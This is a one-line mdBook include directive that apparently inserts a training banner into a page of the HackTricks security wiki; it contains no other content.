{{#include ../../banners/hacktricks-training.md}}
